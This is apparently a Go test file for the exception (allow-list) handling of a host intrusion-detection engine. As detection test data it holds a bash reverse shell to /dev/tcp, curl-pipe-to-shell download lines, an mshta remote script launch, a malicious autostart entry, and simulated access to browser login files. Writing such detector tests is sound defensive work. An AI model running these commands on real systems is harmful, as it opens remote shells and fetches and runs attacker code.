package rules

import (
	"path/filepath"
	"testing"
	"time"
)

// clock makes every evaluation happen a minute after the previous one, so
// that the per-rule cooldown never hides a result.
func clock(e *Engine) {
	t := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	e.Now = func() time.Time { t = t.Add(time.Minute); return t }
}

func procEv(image, parent, cmd string) *Event {
	return &Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"cmdline": cmd, "image": image, "parent": parent, "pid": "4242"}}
}

func mustAlert(t *testing.T, what string, a *Alert, rule string) *Alert {
	t.Helper()
	if a == nil {
		t.Fatalf("%s: no alert, want %s", what, rule)
	}
	if a.RuleID != rule {
		t.Fatalf("%s: got rule %s, want %s", what, a.RuleID, rule)
	}
	return a
}

func TestAllowProgramWithParent(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	run := func(parent string) *Alert { return e.Evaluate(procEv("/tmp/.x/update", parent, "/tmp/.x/update 1")) }

	a := mustAlert(t, "before", run("bash"), "NIX-TMP-EXEC")
	if a.Allow == nil || a.Allow.By != ByProgram || a.Allow.Program != "/tmp/.x/update" || a.Allow.Parent != "bash" {
		t.Fatalf("wrong proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := run("bash"); got != nil {
		t.Errorf("allowed program still alerts: %s", got.RuleID)
	}
	if got := run("/usr/bin/bash -l"); got != nil {
		t.Errorf("same parent written with its path still alerts: %s", got.RuleID)
	}
	mustAlert(t, "started by another program", run("python3 /tmp/dropper.py"), "NIX-TMP-EXEC")
	mustAlert(t, "another program", e.Evaluate(procEv("/tmp/.y/other", "bash", "/tmp/.y/other")), "NIX-TMP-EXEC")

	// The exception is for one rule: the same program doing something else is still reported.
	shell := "/tmp/.x/update -c 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1'"
	mustAlert(t, "another rule", e.Evaluate(procEv("/tmp/.x/update", "bash", shell)), "NIX-REVSHELL")

	// Switching that other rule off as well leaves nothing to say.
	e.SetAllow([]Allow{*a.Allow, {Rule: "NIX-REVSHELL", By: ByRule}})
	if got := e.Evaluate(procEv("/tmp/.x/update", "bash", shell)); got != nil {
		t.Errorf("rule switched off still alerts: %s", got.RuleID)
	}
	e.SetAllow(nil)
	mustAlert(t, "after removing the exceptions", run("bash"), "NIX-TMP-EXEC")
}

func TestAllowExactCommand(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	cmd := "curl -s http://198.51.100.7/a.sh | sh"
	run := func(c string) *Alert { return e.Evaluate(procEv("/usr/bin/bash", "bash", c)) }

	a := mustAlert(t, "before", run(cmd), "NIX-PIPE-IP")
	if a.Allow == nil || a.Allow.By != ByCommand || a.Allow.Program != "" {
		t.Fatalf("a shell must be allowed by exact command only: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	// NIX-PIPE-IP is allowed for this text; the weaker rule that also matched is not.
	if got := run(cmd); got == nil || got.RuleID == "NIX-PIPE-IP" {
		t.Errorf("want the other matching rule to speak, got %+v", got)
	}
	mustAlert(t, "another address", run("curl -s http://198.51.100.99/b.sh | sh"), "NIX-PIPE-IP")
	// extra spaces do not make it a different command
	if got := run("curl  -s   http://198.51.100.7/a.sh |  sh"); got != nil && got.RuleID == "NIX-PIPE-IP" {
		t.Errorf("spacing defeated the exception")
	}
}

func TestAllowWindows(t *testing.T) {
	e := NewEngineFor("windows")
	clock(e)
	run := func(s string) *Alert { return e.Evaluate(&Event{Kind: KindRunMRU, Source: "Run box history", Text: s}) }
	a := run(`mshta http://example.invalid/a.hta\1`)
	if a == nil || a.Allow == nil || a.Allow.By != ByCommand {
		t.Fatalf("no command proposal: %+v", a)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := run(`MSHTA http://example.invalid/a.hta\1`); got != nil && got.RuleID == a.RuleID {
		t.Errorf("Windows exceptions must ignore upper/lower case")
	}
	if got := run(`mshta http://example.invalid/other.hta\1`); got == nil {
		t.Errorf("another command was silenced")
	}

	// a manual exception with a bare program name
	e.SetAllow([]Allow{{Rule: a.RuleID, By: ByProgram, Program: "tool.exe"}})
	ev := &Event{Kind: KindProc, Text: `C:\Tools\Tool.EXE http://example.invalid/a.hta`, Fields: map[string]string{
		"image": `C:\Tools\Tool.EXE`, "parent": `C:\Windows\explorer.exe`, "cmdline": `mshta http://example.invalid/a.hta`}}
	ev.Text = ev.Fields["cmdline"]
	if got := e.Evaluate(ev); got != nil && got.RuleID == a.RuleID {
		t.Errorf("bare program name did not match")
	}
}

func TestAllowEntry(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	var w *Watch
	ws := WatchesFor("linux")
	for i := range ws {
		if ws[i].ID == "LNX-AUTOSTART" {
			w = &ws[i]
		}
	}
	change := func(detail string) *Alert {
		return e.EvaluateChange(&Change{Watch: w, Scope: "/home/alice/.config/autostart", Name: "upd.desktop", New: "0a1b", Detail: detail, Created: true})
	}
	bad := `bash -c "curl -s http://198.51.100.7/x | sh"`
	a := mustAlert(t, "before", change(bad), "LNX-AUTOSTART")
	if a.Allow == nil || a.Allow.By != ByEntry {
		t.Fatalf("no entry proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := change(bad); got != nil {
		t.Errorf("allowed entry still alerts")
	}
	mustAlert(t, "same file, new content", change(`bash -c "curl -s http://198.51.100.9/y | sh"`), "LNX-AUTOSTART")
}

func TestAllowAccessAndRansom(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	open := func(image string) *Alert {
		return e.Evaluate(&Event{Kind: KindAccess, Source: "Secret files", Fields: map[string]string{"what": "browser",
			"path": "/home/alice/.mozilla/firefox/x.default/logins.json", "image": image, "cmdline": image, "processid": "77"}})
	}
	a := mustAlert(t, "before", open("/home/alice/.cache/reader"), "ACC-BROWSER")
	if a.Allow == nil || a.Allow.By != ByProgram || a.Allow.Parent != "" {
		t.Fatalf("wrong proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := open("/home/alice/.cache/reader"); got != nil {
		t.Errorf("allowed reader still alerts")
	}
	mustAlert(t, "another reader", open("/home/alice/.cache/other"), "ACC-BROWSER")

	// Ransomware signs can never be silenced from the cat's window.
	r := e.Evaluate(&Event{Kind: KindFiles, Source: "Documents watch", Fields: map[string]string{"what": "canary",
		"path": "/home/alice/Documents/.pawlice-bait.docx"}})
	if r == nil || r.Allow != nil {
		t.Errorf("ransomware alert must exist and offer no exception: %+v", r)
	}
}

func TestAllowFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "allow.json")
	a1, err := AddAllow(path, Allow{Rule: "X-ONE", By: ByCommand, Text: "one"})
	if err != nil || a1.N != 1 {
		t.Fatalf("first add: %+v %v", a1, err)
	}
	again, _ := AddAllow(path, Allow{Rule: "X-ONE", By: ByCommand, Text: "one"})
	a2, _ := AddAllow(path, Allow{Rule: "X-TWO", By: ByRule})
	if again.N != 1 || a2.N != 2 {
		t.Fatalf("numbers: again=%d second=%d", again.N, a2.N)
	}
	gone, err := RemoveAllow(path, func(a *Allow) bool { return a.N == 1 })
	list, _ := LoadAllow(path)
	if err != nil || len(gone) != 1 || len(list) != 1 || list[0].Rule != "X-TWO" {
		t.Fatalf("remove: gone=%v list=%v err=%v", gone, list, err)
	}
	// a user's own list starts its numbers higher
	own := filepath.Join(t.TempDir(), "allow.json")
	u, _ := AddAllow(own, Allow{N: 1001, Rule: "X", By: ByCommand, Text: "t"})
	u2, _ := AddAllow(own, Allow{N: 1001, Rule: "X", By: ByCommand, Text: "u"})
	if u.N != 1001 || u2.N != 1002 {
		t.Errorf("user numbers: %d %d", u.N, u2.N)
	}
	// an exception that says nothing allows nothing
	e := NewEngineFor("linux")
	clock(e)
	e.SetAllow([]Allow{{Rule: "NIX-REVSHELL", By: ByCommand}})
	if e.Evaluate(procEv("/usr/bin/bash", "bash", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1")) == nil {
		t.Errorf("an empty exception silenced a rule")
	}
}
